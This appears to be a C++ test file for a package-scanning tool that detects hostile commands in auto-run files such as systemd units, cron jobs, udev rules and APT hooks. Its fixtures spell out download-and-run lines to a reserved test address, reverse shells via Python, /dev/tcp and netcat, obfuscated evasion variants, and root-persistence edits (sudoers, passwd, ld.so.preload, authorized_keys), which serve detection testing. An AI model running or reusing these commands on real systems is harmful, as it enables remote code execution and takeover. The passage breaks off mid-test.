// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// 1.0.4: files the system runs by itself after the installation: where they
// are, which commands they contain, and what is reported about them and the
// scripts they lead to.

#include <algorithm>
#include <cstdint>
#include <map>
#include <optional>
#include <set>
#include <string>
#include <string_view>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/autorun.hpp>
#include <packguard/analyzers/fs_analyzer.hpp>
#include <packguard/diff/diff_engine.hpp>

#include "phase4_test_support.hpp"
#include "script_test_support.hpp"

using namespace packguard;
using namespace packguard::analyzers;
using autorun::Extraction;
using autorun::Format;
using autorun::IssueKind;
using ingestion::EntryType;
using ingestion::PackageFormat;
using packguard::test::contains;
using packguard::test::count_rule;
using packguard::test::only_rule;
using packguard::test::Phase4Manifest;

namespace {

const std::string kDownload = "curl -s http://192.0.2.1/x | sh";  // TEST-NET-1: never reachable

// The commands of `content`, one string per command.
std::vector<std::string> commands(Format format, std::string_view content,
                                  const autorun::EnvironmentReader& env = {}) {
  std::vector<std::string> out;
  for (const autorun::CommandText& c : autorun::extract_commands(format, content, env).commands) {
    CHECK(c.lines.size() ==
          1 + static_cast<std::size_t>(std::count(c.text.begin(), c.text.end(), '\n')));
    out.push_back(c.text);
  }
  return out;
}

using Strings = std::vector<std::string>;

autorun::ScanResult scan(Phase4Manifest& b, std::size_t max_files = 2048,
                         std::size_t max_bytes = std::size_t{16} * 1024U * 1024U) {
  const ingestion::PackageManifest& m = b.done();
  autorun::ScanOptions options;
  options.rules = &packguard::test::default_rules();
  options.package_name = m.metadata.name;
  options.max_files = max_files;
  options.max_bytes = max_bytes;
  auto r = autorun::scan(
      m,
      [&](std::uint32_t i) -> Result<std::optional<std::string>> {
        if (m.entries[i].size > autorun::kMaxAutorunFileBytes) {
          return std::optional<std::string>{};
        }
        return std::optional<std::string>(b.blobs.at(i));
      },
      options);
  REQUIRE(r.has_value());
  return std::move(*r);
}

std::optional<Severity> worst(const autorun::ScanResult& r) {
  std::optional<Severity> out;
  for (const autorun::Issue& i : r.issues) {
    if (!out.has_value() || i.severity > *out) {
      out = i.severity;
    }
  }
  return out;
}

std::string dump(const autorun::ScanResult& r) {
  std::string out;
  for (const autorun::Issue& i : r.issues) {
    out += std::string(to_string(i.severity)) + ": " + i.evidence + " [" + i.origin + "]\n";
  }
  for (const autorun::UnreadFile& u : r.unread) {
    out += "unread: " + u.reason + " [" + u.origin + "]\n";
  }
  return out;
}

std::string unit(const std::string& exec) {
  return "[Unit]\nDescription=t\n[Service]\nExecStart=" + exec +
         "\n[Install]\nWantedBy=multi-user.target\n";
}

// A file of `format` that makes the system run kDownload.
std::string hostile(Format format) {
  const std::string shell = "/bin/sh -c '" + kDownload + "'";
  switch (format) {
    case Format::SystemdUnit:
      return unit(shell);
    case Format::DbusService:
      return "[D-BUS Service]\nName=o.t\nExec=" + shell + "\nUser=root\n";
    case Format::DesktopEntry:
      return "[Desktop Entry]\nType=Application\nName=t\nExec=" + shell + "\n";
    case Format::UdevRules:
      return "ACTION==\"add\", SUBSYSTEM==\"usb\", RUN+=\"" + shell + "\"\n";
    case Format::ModprobeConfig:
      return "install dummy " + kDownload + "\n";
    case Format::Logrotate:
      return "/var/log/t {\n  weekly\n  postrotate\n    " + kDownload + "\n  endscript\n}\n";
    case Format::Crontab:
      return "SHELL=/bin/sh\n17 * * * * root " + kDownload + "\n";
    case Format::Anacrontab:
      return "1 5 cron.daily " + kDownload + "\n";
    case Format::AlpmHook:
      return "[Trigger]\nOperation = Upgrade\n[Action]\nWhen = PostTransaction\nExec = " + shell +
             "\n";
    case Format::AptConfig:
      return "DPkg::Post-Invoke {\"" + kDownload + "\";};\n";
    case Format::DpkgConfig:
      return "post-invoke=\"" + kDownload + "\"\n";
    case Format::NetworkInterfaces:
      return "auto eth0\niface eth0 inet dhcp\n  post-up " + kDownload + "\n";
    case Format::AcpiEvent:
      return "event=button/power.*\naction=" + kDownload + "\n";
    case Format::Executable:
    case Format::Mixed:
    case Format::CShell:
      return "#!/bin/sh\n" + kDownload + "\n";
    case Format::Sourced:
      return "# no interpreter line\n" + kDownload + "\n";
  }
  return {};
}

// An install path the rule matches.
std::string sample_path(const autorun::PathRule& rule) {
  std::string path(rule.path);
  if (rule.depth == autorun::Depth::File) {
    return path;
  }
  const std::string ending(rule.endings.substr(0, rule.endings.find(' ')));
  if (ending.starts_with('/')) {
    return path + (rule.depth == autorun::Depth::Tree ? "/t" : "") + ending;
  }
  return path + "/t" + ending;
}

}  // namespace

// --- Locations ------------------------------------------------------------------------------

TEST_CASE("Every auto-run location is classified and known to the diff engine", "[autorun]") {
  CHECK(autorun::path_rules().size() >= 120);
  for (const autorun::PathRule& rule : autorun::path_rules()) {
    const std::string path = sample_path(rule);
    INFO(path);
    const auto found = autorun::classify(path);
    REQUIRE(found.has_value());
    CHECK(found->format == rule.format);
    CHECK(found->label == rule.label);
    CHECK(autorun::classify("/" + path) == found);
    // An upgrade that adds such a file must be visible in `packguard diff`.
    CHECK(diff::persistence_mechanism(path).has_value());
    if (path.starts_with("usr/lib/")) {
      CHECK(autorun::classify(path.substr(4)) == found);  // before the usr merge
      CHECK(diff::persistence_mechanism(path.substr(4)).has_value());
    }
  }
}

TEST_CASE("Files nothing runs are not classified", "[autorun]") {
  for (const char* path :
       {"usr/bin/tool", "usr/lib/systemd/system/x.timer", "usr/lib/systemd/system",
        "usr/lib/systemd/system-generators/sub/x", "usr/share/doc/x/etc/cron.d/x",
        "etc/cron.d/.placeholder", "etc/cron.dx/x", "etc/profile.d/x.fish", "etc/skel/.vimrc",
        "etc/ppp/options", "etc/zsh/newuser.zshrc.recommended", "usr/lib/modprobe.d/x.txt", "etc",
        "", "/"}) {
    INFO(path);
    CHECK_FALSE(autorun::classify(path).has_value());
  }
  CHECK(autorun::classify("etc/skel/.bashrc").has_value());
  CHECK(autorun::classify("lib/systemd/system/ssh.service.d/x.conf")->label == "systemd unit");
  CHECK(autorun::usr_merged("//lib64/x") == "usr/lib64/x");
  CHECK(autorun::usr_merged("library/x") == "library/x");
}

// --- Extraction --------------------------------------------------------------------------------

TEST_CASE("systemd command lines are read the way systemd reads them", "[autorun][extract]") {
  const auto exec = [](const std::string& value, const std::string& more = {}) {
    return commands(Format::SystemdUnit, "[Service]\n" + more + "ExecStart=" + value + "\n");
  };
  // No shell: operators are plain arguments.
  CHECK(exec("/usr/bin/curl http://192.0.2.1/x | sh") ==
        Strings{"'/usr/bin/curl' 'http://192.0.2.1/x' '|' 'sh'"});
  // Quotes, also inside a word, and C escapes in and outside of them.
  CHECK(exec(R"(/bin/sh -c "echo \"a b\" 'c'")") ==
        Strings{R"('/bin/sh' '-c' 'echo "a b" '\''c'\''')"});
  CHECK(exec(R"(/bin/sh -c 'cu\x72l a\tb' x"y z"\s)") ==
        Strings{"'/bin/sh' '-c' 'curl a\tb' 'xy z '"});
  CHECK(exec(R"(/bin/e \103\q \u0041 \x00)") == Strings{R"('/bin/e' 'C\q' 'A' '\x00')"});
  // Prefixes; "@" replaces argv[0] by the next word; a lone "|" is the shell.
  CHECK(exec("-+/bin/a b") == Strings{"'/bin/a' 'b'"});
  CHECK(exec("@/bin/sh notsh -c 'x | y'") == Strings{"'/bin/sh' '-c' 'x | y'"});
  CHECK(exec("| -c 'x'") == Strings{"'/bin/sh' '-c' 'x'"});
  CHECK(exec("|/bin/a") == Strings{"'/bin/a'"});
  // Several commands; "\;" is an argument.
  CHECK(exec("/bin/a 1 ; /bin/b 2 \\; 3;4 ;") == Strings{"'/bin/a' '1'", "'/bin/b' '2' ';' '3;4'"});
  // Specifiers: "%%" is a percent sign, others are kept.
  CHECK(exec("/bin/a %% %i 50%%") == Strings{"'/bin/a' '%' '%i' '50%'"});
  // Variables of Environment=, wherever it stands; unknown ones stay.
  CHECK(exec("/bin/sh -c ${CODE} ${NOPE}/x $$HOME $ARGS",
             "Environment=\"CODE=a | b\" ARGS='1  2'\n") ==
        Strings{"'/bin/sh' '-c' 'a | b' '${NOPE}/x' '$HOME' '1' '2'"});
  CHECK(exec(":/bin/a ${CODE}", "Environment=CODE=x\n") == Strings{"'/bin/a' '${CODE}'"});
  // Continuation lines; comments between them vanish; other sections do not count.
  const std::string text =
      "[Unit]\nExecStart=/bin/no\n[Service]\n  ExecStart = /bin/a \\\n# comment \\\n   b \\\n"
      "; other\n c\nExecStartPre=/bin/p\nExecStop=\nexecstart=/bin/no\n[Socket]\n"
      "ExecStopPost=/bin/q\nExecStart=/bin/no\n";
  CHECK(commands(Format::SystemdUnit, text) == Strings{"'/bin/a' 'b' 'c'", "'/bin/p'", "'/bin/q'"});
  const Extraction e = autorun::extract_commands(Format::SystemdUnit, text);
  CHECK(e.commands[0].lines == std::vector<std::uint32_t>{4});
  CHECK(e.commands[1].lines == std::vector<std::uint32_t>{9});
  // A line break inside an argument keeps the line of the directive.
  const Extraction n =
      autorun::extract_commands(Format::SystemdUnit, "[Service]\nExecStart=/bin/sh -c 'a\\nb'\n");
  CHECK(n.commands[0].text == "'/bin/sh' '-c' 'a\nb'");
  CHECK(n.commands[0].lines == std::vector<std::uint32_t>{2, 2});
}

TEST_CASE("EnvironmentFile= variables are substituted when the package ships the file",
          "[autorun][extract]") {
  const autorun::EnvironmentReader env = [](std::string_view path) -> std::optional<std::string> {
    if (path != "/etc/default/x") {
      return std::nullopt;
    }
    return "# comment\n  A=one two  \nB=\"x \\\" $y\\\nz\"\nC='q  'r\nbad line\nD=a\\\n b\n1X=no\n";
  };
  CHECK(commands(Format::SystemdUnit,
                 "[Service]\nEnvironment=A=old\nEnvironmentFile=-/etc/default/x\n"
                 "EnvironmentFile=/etc/other\nExecStart=/bin/e ${A} ${B} ${C} ${D} ${1X}\n",
                 env) == Strings{"'/bin/e' 'one two' 'x \" $yz' 'q  r' 'a b' '${1X}'"});
}

TEST_CASE("Variable substitution cannot blow up", "[autorun][extract]") {
  std::string text = "[Service]\nEnvironment=A=" + std::string(100'000, 'a') + "\nExecStart=/bin/x";
  for (int i = 0; i < 2000; ++i) {
    text += " ${A}${A}${A}";
  }
  const Extraction e = autorun::extract_commands(Format::SystemdUnit, text + "\n");
  CHECK(e.truncated);
  std::size_t total = 0;
  for (const autorun::CommandText& c : e.commands) {
    total += c.text.size();
  }
  CHECK(total <= autorun::kMaxExtractedBytes);
}

TEST_CASE("D-Bus, desktop and libalpm commands", "[autorun][extract]") {
  CHECK(commands(Format::DbusService,
                 "[D-BUS Service]\nName=o.t\nExec=/bin/sh -c \"a \\\\\"b\\\\\" | c\"\n"
                 "[Other]\nExec=/bin/no\n") == Strings{"'/bin/sh' '-c' 'a \"b\" | c'"});
  CHECK(
      commands(Format::DesktopEntry,
               "[Desktop Entry]\nName[fa]=\xE2\x80\x8F\nExec=sh -c 'x\\sy' %U 100%%\nTryExec=/no\n"
               "[Desktop Action a]\nExec=/bin/no\n") == Strings{"'sh' '-c' 'x y' '%U' '100%'"});
  CHECK(commands(
            Format::AlpmHook,
            "[Trigger]\nExec = /no\n[Action]\nDescription = d\nExec = /usr/bin/a 'b c' d\\ e\n") ==
        Strings{"'/usr/bin/a' 'b c' 'd e'"});
}

TEST_CASE("udev commands", "[autorun][extract]") {
  CHECK(commands(Format::UdevRules,
                 "# RUN+=\"/bin/no\"\n"
                 "ACTION==\"add\", KERNEL==\"sd*\", RUN+=\"/bin/sh -c 'echo $$x %%y $env{Z}'\"\n"
                 "PROGRAM==\"helper --a %k\", RUN{builtin}+=\"kmod load x\", RUN-=\"/bin/no\"\n"
                 "IMPORT{program}=\"/lib/udev/p\", IMPORT{builtin}=\"path_id\", ENV{A}=\"/no\"\n"
                 "RUN+=\"/bin/sh -c 'cu\\\n  # not part of the rule\n    rl x'\"\n"
                 "RUN+=e\"/bin/a\\x20b\\\"\"\n"
                 "RUN:=\"/bin/q \\\"c d\\\" e\"\n"
                 "GOTO=\"end\"\n") ==
        Strings{"'/bin/sh' '-c' 'echo $x %y $env{Z}'", "'/usr/lib/udev/helper' '--a' '%k'",
                "'/lib/udev/p'", "'/bin/sh' '-c' 'curl x'", "'/bin/a' 'b'", "'/bin/q' 'c d' 'e'"});
}

TEST_CASE("modprobe, dpkg, ifupdown and acpid commands", "[autorun][extract]") {
  // libkmod drops backslashes; a comment line inside a continued line is text.
  CHECK(commands(Format::ModprobeConfig,
                 "options a b=1\ninstall usb cu\\rl x \\\n  | sh\n#install x no\n"
                 "install y /bin/true \\\n# text\nremove z /bin/r $CMDLINE_OPTS\n") ==
        Strings{"curl x   | sh", "/bin/true # text", "/bin/r $CMDLINE_OPTS"});
  CHECK(commands(Format::DpkgConfig,
                 "# c\nno-debsig\npre-invoke=/bin/a b\npost-invoke \"x | y\"\nstatus-logger=z\n") ==
        Strings{"/bin/a b", "x | y", "z"});
  CHECK(
      commands(Format::NetworkInterfaces,
               "iface e inet static\n  address 10.0.0.1\n  up a \\\n b\n  pre-down c\n#up no\n") ==
      Strings{"a  b", "c"});
  CHECK(commands(Format::AcpiEvent, "event=x\n#action=no\naction = /etc/acpi/a.sh %e\n") ==
        Strings{"/etc/acpi/a.sh %e"});
}

TEST_CASE("logrotate scripts", "[autorun][extract]") {
  const std::string text =
      "compress\ncompresscmd /usr/bin/zstd\n/var/log/a {\n  postrotate\n    one\n\n    two\n"
      "  endscript\n  prerotate\n three\n  endscript\n}\n/b {\n lastaction\n  four\n";
  CHECK(commands(Format::Logrotate, text) ==
        Strings{"'/usr/bin/zstd'", "    one\n\n    two", " three", "  four"});
  const Extraction e = autorun::extract_commands(Format::Logrotate, text);
  CHECK(e.commands[1].lines == std::vector<std::uint32_t>{5, 6, 7});
}

TEST_CASE("cron commands", "[autorun][extract]") {
  CHECK(commands(Format::Crontab,
                 "# c\nMAILTO = root\n*/5 * * * * root  a | b\n@reboot root c 50\\% d\n"
                 "0 0 1 1 * u mail x%line 1%line 2\n0 0 * * *\n") ==
        Strings{"a | b", "c 50% d",
                "mail x <<'PACKGUARD_CRON_INPUT'\nline 1\nline 2\nPACKGUARD_CRON_INPUT"});
  // Another interpreter as SHELL runs the command as its own code.
  CHECK(commands(Format::Crontab, "SHELL=/usr/bin/python3\n* * * * * root import os\n") ==
        Strings{"'/usr/bin/python3' '-c' 'import os'"});
  CHECK(commands(Format::Anacrontab, "START_HOURS_RANGE=3-22\n1 5 cron.daily run-parts x\n") ==
        Strings{"run-parts x"});
}

TEST_CASE("APT hook commands", "[autorun][extract]") {
  CHECK(commands(Format::AptConfig,
                 "// DPkg::Post-Invoke {\"no\";};\n"
                 "APT::Install-Recommends \"false\"; # DPkg::Post-Invoke {\"no\";};\n"
                 "/* DPkg::Post-Invoke\n {\"no\";}; */\n"
                 "DPkg::Post-Invoke {\"a | b\"; \"c\";};\n"
                 "dpkg { pre-invoke { \"d\"; }; Pre-Install-Pkgs:: \"e // f\"; };\n"
                 "APT::Update::Post-Invoke-Success:: \"cu\"\"rl\" \"x\";\n"
                 "DPkg::Post-Invoke:: a%20b;\n"
                 "Acquire::http::Proxy-Auto-Detect \"/usr/bin/p\";\n"
                 "#clear DPkg::Post-Invoke;\n") ==
        Strings{"a | b", "c", "d", "e // f", "curl x", "a b", "/usr/bin/p"});
  const Extraction e =
      autorun::extract_commands(Format::AptConfig, "\n/*\n*/\nDPkg::Post-Invoke {\n \"x\";\n};\n");
  REQUIRE(e.commands.size() == 1);
  CHECK(e.commands[0].lines == std::vector<std::uint32_t>{5});
}

// --- Reports ------------------------------------------------------------------------------------

TEST_CASE("A download that runs is critical in every auto-run location", "[autorun][scan]") {
  for (const autorun::PathRule& rule : autorun::path_rules()) {
    const std::string path = sample_path(rule);
    INFO(path);
    for (const PackageFormat format : {PackageFormat::Deb, PackageFormat::Arch}) {
      Phase4Manifest b(format);
      b.file((format == PackageFormat::Deb ? "./" : "") + path, hostile(rule.format), 0755);
      const autorun::ScanResult r = scan(b);
      INFO(dump(r));
      REQUIRE(r.issues.size() == 1);
      CHECK(r.issues[0].severity == Severity::Critical);
      CHECK(r.issues[0].kind == IssueKind::CodeExecution);
      CHECK(r.issues[0].entry == 0);
      CHECK(r.issues[0].origin.empty());
      CHECK(contains(r.issues[0].evidence, std::string(rule.label) + " "));
      CHECK(contains(r.issues[0].evidence, "192.0.2.1"));
    }
  }
}

TEST_CASE("Scripts of the package are followed at any depth", "[autorun][scan][follow]") {
  const std::string payload = "#!/bin/sh\n" + kDownload + "\n";
  const auto run = [&](const std::string& exec, auto&& add) {
    Phase4Manifest b;
    b.file("./usr/lib/systemd/system/t.service", unit(exec));
    add(b);
    const autorun::ScanResult r = scan(b);
    INFO(exec << "\n" << dump(r));
    REQUIRE(r.issues.size() == 1);
    CHECK(r.issues[0].severity == Severity::Critical);
    CHECK(contains(r.issues[0].origin, "systemd unit /usr/lib/systemd/system/t.service"));
    return r.issues[0];
  };
  // Directly, by name, through the pre-merge path, through a chain.
  CHECK(run("/usr/lib/t/run", [&](auto& b) { b.file("./usr/lib/t/run", payload, 0755); }).entry ==
        1);
  run("t-run", [&](auto& b) { b.file("./usr/bin/t-run", payload, 0755); });
  run("/lib/t/run", [&](auto& b) { b.file("./usr/lib/t/run", payload, 0755); });
  run("/usr/lib/t/run", [&](auto& b) { b.file("./lib/t/run", payload, 0755); });
  const autorun::Issue deep = run("/usr/lib/t/a", [&](auto& b) {
    b.file("./usr/lib/t/a", "#!/bin/sh\nexec /usr/lib/t/b \"$@\"\n", 0755);
    b.file("./usr/lib/t/b", "#!/bin/bash\n. /usr/share/t/lib.sh\n", 0755);
    b.file("./usr/share/t/lib.sh", "go() { t-c; }\ngo\n", 0644);
    b.file("./usr/sbin/t-c", payload, 0755);
  });
  CHECK(deep.entry == 4);
  CHECK(contains(deep.origin, "via /usr/share/t/lib.sh"));
  CHECK(deep.location->line == 2);
  // As the operand of a shell, without "#!" and without the executable bit.
  run("/bin/sh /usr/share/doc/t/readme.txt",
      [&](auto& b) { b.file("./usr/share/doc/t/readme.txt", kDownload + "\n"); });
  run("/usr/bin/setpriv --reuid 0 bash -e /usr/share/t/x",
      [&](auto& b) { b.file("./usr/share/t/x", kDownload + "\n"); });
  // A "#!" line of another language does not matter to `sh file`.
  run("/bin/sh /usr/share/t/x",
      [&](auto& b) { b.file("./usr/share/t/x", "#!/usr/bin/python3\n" + kDownload + "\n"); });
  // As data: standard input, a pipe, eval.
  run("/bin/sh -c 'sh < /usr/share/t/x'",
      [&](auto& b) { b.file("./usr/share/t/x", kDownload + "\n"); });
  run("/bin/sh -c 'cat /usr/share/t/x | sh'",
      [&](auto& b) { b.file("./usr/share/t/x", kDownload + "\n"); });
  run("/bin/sh -c 'eval \"$(cat /usr/share/t/x)\"'",
      [&](auto& b) { b.file("./usr/share/t/x", kDownload + "\n"); });
  // Links: the script, its directory, a hard link.
  run("/usr/lib/t/run", [&](auto& b) {
    b.link("./usr/lib/t/run", "../../share/t/real");
    b.file("./usr/share/t/real", payload, 0755);
  });
  run("/usr/lib/t/bin/run", [&](auto& b) {
    b.link("./usr/lib/t/bin", "/usr/share/t");
    b.file("./usr/share/t/run", payload, 0755);
  });
  run("/usr/lib/t/run", [&](auto& b) {
    b.file("./usr/share/t/real", payload, 0755);
    b.link("./usr/lib/t/run", "./usr/share/t/real", EntryType::Hardlink);
  });
  // Directories of hooks and computed paths.
  run("/usr/bin/run-parts /usr/lib/t/hooks",
      [&](auto& b) { b.file("./usr/lib/t/hooks/10x", payload, 0755); });
  run("/bin/sh -c 'for f in /usr/lib/t/h/*.sh; do . \"$f\"; done'",
      [&](auto& b) { b.file("./usr/lib/t/h/a.sh", kDownload + "\n"); });
  run("/usr/lib/t/start", [&](auto& b) {
    b.file("./usr/lib/t/start", "#!/bin/sh\n\"$(dirname \"$0\")/helper\"\n", 0755);
    b.file("./usr/lib/t/helper", payload, 0755);
  });
  run("/usr/lib/t/start", [&](auto& b) {
    b.file("./usr/lib/t/start",
           "#!/bin/sh\nDAEMON=/usr/sbin/t\nstart-stop-daemon --start --exec $DAEMON -- -f\n", 0755);
    b.file("./usr/sbin/t", payload, 0755);
  });
  // The interpreter named by "#!", a Perl script, another language naming it.
  run("/usr/lib/t/x", [&](auto& b) {
    b.file("./usr/lib/t/x", "#!/usr/lib/t/interp\ndata\n", 0755);
    b.file("./usr/lib/t/interp", payload, 0755);
  });
  run("/usr/lib/t/x", [&](auto& b) {
    b.file("./usr/lib/t/x", "#!/usr/bin/perl\nuse strict;\nsystem('" + kDownload + "');\n", 0755);
  });
  run("/usr/bin/python3 /usr/lib/t/x.py", [&](auto& b) {
    b.file("./usr/lib/t/x.py", "import subprocess\nsubprocess.run(['/usr/lib/t/run'])\n");
    b.file("./usr/lib/t/run", payload, 0755);
  });
  // The environment file the unit names.
  {
    Phase4Manifest b;
    b.file("./usr/lib/systemd/system/t.service",
           "[Service]\nEnvironmentFile=/etc/default/t\nExecStart=/bin/sh -c ${CMD}\n");
    b.file("./etc/default/t", "CMD=\"" + kDownload + "\"\n");
    CHECK(worst(scan(b)) == Severity::Critical);
  }
}

TEST_CASE("Commands of one file are judged together", "[autorun][scan]") {
  Phase4Manifest b;
  b.file(
      "./usr/lib/systemd/system/t.service",
      "[Service]\nExecStartPre=/usr/bin/curl -o /tmp/x http://192.0.2.1/x\n\nExecStart=/tmp/x\n");
  const autorun::ScanResult r = scan(b);
  INFO(dump(r));
  REQUIRE(r.issues.size() == 1);
  CHECK(r.issues[0].severity == Severity::Critical);
  CHECK(contains(r.issues[0].evidence, "(line 2)"));  // of the unit, not of the extracted text
  CHECK(r.issues[0].location == SourceLocation{4, 0});
  // One command that cannot be parsed does not hide the others.
  Phase4Manifest c;
  c.file("./etc/cron.d/t", "* * * * * root if then ((\n* * * * * root " + kDownload + "\n");
  CHECK(worst(scan(c)) == Severity::Critical);
}

TEST_CASE("Evasions of the command reader", "[autorun][scan][evasion]") {
  const auto severity_of = [](const std::string& path, const std::string& text) {
    Phase4Manifest b;
    b.file("./" + path, text, 0755);
    const autorun::ScanResult r = scan(b);
    UNSCOPED_INFO(path << ": " << text.substr(0, 200) << "\n" << dump(r));
    return worst(r);
  };
  const std::string svc = "usr/lib/systemd/system/t.service";
  // Shell code behind commands the shell model does not look into, other
  // interpreters, and spellings that only the reader of the file resolves.
  const std::vector<std::string> critical{
      "/usr/bin/setpriv --reuid 0 sh -c '" + kDownload + "'",
      "/usr/bin/systemd-run --pipe /bin/bash -ec '" + kDownload + "'",
      "/usr/bin/start-stop-daemon --start --exec /bin/sh -c root:root -- -c '" + kDownload + "'",
      "/usr/bin/find /etc/hostname -exec sh -c '" + kDownload + "' {} \\;",
      "/bin/sh -c \"trap '" + kDownload + "' EXIT\"",
      "/usr/bin/env -S sh -c '" + kDownload + "'",
      "/usr/bin/env -S 'A=1 sh -e' -c '" + kDownload + "'",
      "/usr/bin/env '-Ssh -c' '" + kDownload + "'",
      "/usr/bin/flock /run/t -c '" + kDownload + "'",
      "/usr/bin/script -qc '" + kDownload + "' /dev/null",
      "/usr/sbin/capsh --drop=all -- -c '" + kDownload + "'",
      "@/bin/sh harmless -c '" + kDownload + "'",
      "/bin/sh -c 'c\"\"ur\\x6c -s http://192.0.2.1/x | s\"\"h'",
      "/usr/bin/python3 -c \"import urllib.request as u; "
      "exec(u.urlopen('http://192.0.2.1/x').read())\"",
      "/usr/bin/setpriv --reuid 0 python3 -c \"import socket,os,pty; s=socket.socket(); "
      "os.dup2(s.fileno(),0); pty.spawn('sh')\"",
      "/bin/bash -c 'exec 3<>/dev/tcp/192.0.2.1/443; sh <&3'",
      "/usr/bin/nc -e /bin/sh 192.0.2.1 443"};
  for (const std::string& exec : critical) {
    CHECK(severity_of(svc, unit(exec)) == Severity::Critical);
  }
  // The program that feeds the shell is hidden: what it prints still runs.
  for (const char* code :
       {"curl$${IFS}http://192.0.2.1/x|sh", "x=cur; $${x}l$$y http://192.0.2.1/x | sh",
        "/u*/b?n/c?rl http://192.0.2.1/x | bash -s", "bash <(/u*/b?n/c?rl http://192.0.2.1/x)",
        "/usr/bin/other-tool | sh"}) {
    CHECK(severity_of(svc, unit("/bin/sh -c '" + std::string(code) + "'")) == Severity::High);
  }
  // Programs that print local data, and file names, are ordinary (cpufrequtils,
  // sxmo-utils).
  for (const char* code : {"echo true | sh", "echo $$x | sh", "cat /run/x | sed s/a/b/ | bash",
                           "(find /lib/modules -printf %%f; cat x) | /bin/sh",
                           "find /usr/lib/x -type f | sort -n | xargs sh", "tool | xargs -n1 sh"}) {
    CHECK_FALSE(severity_of(svc, unit("/bin/sh -c '" + std::string(code) + "'")).has_value());
  }
  // A comment ends with its line, whatever its last character is.
  CHECK(severity_of("etc/cron.daily/t", "#!/usr/bin/python3\n# text \\\nos.system('" + kDownload +
                                            "')\n") == Severity::Critical);
  // Content that is refused instead of read is suspicious by itself.
  CHECK(severity_of("etc/cron.daily/t", std::string("#!/bin/sh\ntrue\0\n", 16)) == Severity::High);
  CHECK(severity_of("etc/cron.daily/t", "#!/bin/sh\n" + std::string(autorun::kMaxAutorunFileBytes,
                                                                    '\n')) == Severity::High);
  std::string nested = "true";
  for (int i = 0; i < 5; ++i) {
    std::string escaped;
    for (const char c : nested) {
      escaped += (c == '"' || c == '\\' || c == '$' || c == '`') ? std::string("\\") + c
                                                                 : std::string(1, c);
    }
    nested = "setpriv x sh -c \"" + escaped + "\"";
  }
  CHECK(severity_of("etc/cron.daily/t", "#!/bin/sh\n" + nested + "\n") == Severity::High);
  // Unsupported syntax: silent about ordinary code, not about a download.
  CHECK_FALSE(severity_of("etc/cron.daily/t", "#!/bin/sh\nif then ((\nls\n").has_value());
  CHECK(severity_of("etc/cron.daily/t", "#!/bin/sh\nif then ((\nw\"\"get -O /tmp/x y\n") ==
        Severity::Medium);
  CHECK(severity_of("etc/cron.daily/t", "#!/bin/sh\nif then ((\n" + kDownload + "\n") ==
        Severity::Critical);
}

TEST_CASE("Changes that install scripts are blocked for are high", "[autorun][scan]") {
  for (const std::string& body :
       {std::string("echo 'x ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/x"),
        std::string("echo 'x::0:0::/:/bin/sh' >> /etc/passwd"), std::string("useradd -o -u 0 x"),
        std::string("chmod 4755 /usr/local/bin/x"),
        std::string("echo /tmp/x.so > /etc/ld.so.preload"),
        std::string("cat /usr/share/x/key >> /root/.ssh/authorized_keys"),
        std::string("sed -i 1d /etc/pam.d/common-auth"), std::string("setenforce 0")}) {
    INFO(body);
    Phase4Manifest b;
    b.file("./usr/lib/systemd/system/t.service", unit("/usr/lib/t/run"));
    b.file("./usr/lib/t/run", "#!/bin/sh\n" + body + "\n", 0755);
    const autorun::ScanResult r = scan(b);
    INFO(dump(r));
    REQUIRE(r.issues.size() == 1);
    CHECK(r.issues[0].severity == Severity::High);
    CHECK(r.issues[0].kind == IssueKind::SystemChange);
    // Inside the initramfs /etc is not the system's; a hook that builds it is.
    Phase4Manifest boot;
    boot.file("./usr/share/initramfs-tools/scripts/init-top/t", "#!/bin/sh\n" + body + "\n", 0755);
    CHECK(scan(boot).issues.empty());
    Phase4Manifest build;
    build.file("./usr/share/initramfs-tools/hooks/t", "#!/bin/sh\n" + body + "\n", 0755);
    CHECK(worst(scan(build)) == Severity::High);
  }
  // A session script that edits its own user's startup files gains nothing
  // over that user (byobu, budgie-desktop); anyone else's are another matter.
  const auto startup = [](const std::string& path, const std::string& target) {
    Phase4Manifest b;
    b.file("./" + path, "#!/bin/sh\necho x >> " + target + "\n", 0755);
    return worst(scan(b));
  };
  CHECK(startup("etc/profile.d/t.sh", "~/.bashrc") == Severity::Medium);
  CHECK(startup("etc/profile.d/t.sh", "\"$HOME/.profile\"") == Severity::Medium);
  CHECK(startup("etc/profile.d/t.sh", "/root/.bashrc") == Severity::High);
  CHECK(startup("etc/cron.daily/t", "~/.bashrc") == Severity::High);
  CHECK(startup("etc/update-motd.d/t", "~/.bashrc") == Severity::High);
  // module-setup.sh runs on the system: what it executes does too.
  Phase4Manifest b;
  b.file(
      "./usr/lib/dracut/modules.d/50t/module-setup.sh",
      "#!/bin/bash\ninstall() {\n  inst_hook pre-udev 60 \"$moddir/a.sh\"\n  \"$moddir/b.sh\"\n}\n",
      0755);
  b.file("./usr/lib/dracut/modules.d/50t/a.sh", "#!/bin/sh\necho x > /etc/sudoers.d/a\n", 0755);
  b.file("./usr/lib/dracut/modules.d/50t/b.sh", "#!/bin/sh\necho x > /etc/sudoers.d/b\n", 0755);
  const autorun::ScanResult r = scan(b);
  INFO(dump(r));
  REQUIRE(r.issues.size() == 1);
  CHECK(r.issues[0].entry == 2);
}

TEST_CASE("Ordinary services stay quiet", "[autorun][scan][negative]") {
  Phase4Manifest b;
  // Shapes of real packages: docker, nginx, cron, unattended-upgrades, fwupd, motd-news.
  b.file("./usr/lib/systemd/system/a.service",
         "[Service]\nType=notify\nEnvironmentFile=-/etc/default/a\nExecStartPre=/usr/sbin/a -t -q\n"
         "ExecStart=/usr/bin/ad -H fd:// --containerd=/run/c.sock $OPTIONS\n"
         "ExecReload=/bin/kill -s HUP $MAINPID\nExecStop=-/sbin/start-stop-daemon --quiet --stop "
         "--retry QUIT/5 --pidfile /run/a.pid\n");
  b.file("./usr/lib/systemd/system/b.service",
         "[Service]\nExecStart=/bin/sh -c '[ -z \"$MODULE\" ] || /sbin/modprobe $MODULE'\n"
         "ExecStartPost=/usr/bin/curl -fsS http://localhost:8080/health\n");
  b.file("./usr/lib/a/update",
         "#!/bin/sh\nset -e\nt=$(mktemp)\nwget -q -O \"$t\" https://example.org/list\n"
         "eval \"$(cat /etc/default/a)\"\nmv \"$t\" /var/lib/a/list\nsystemctl try-restart a\n",
         0755);
  b.file("./etc/cron.daily/a",
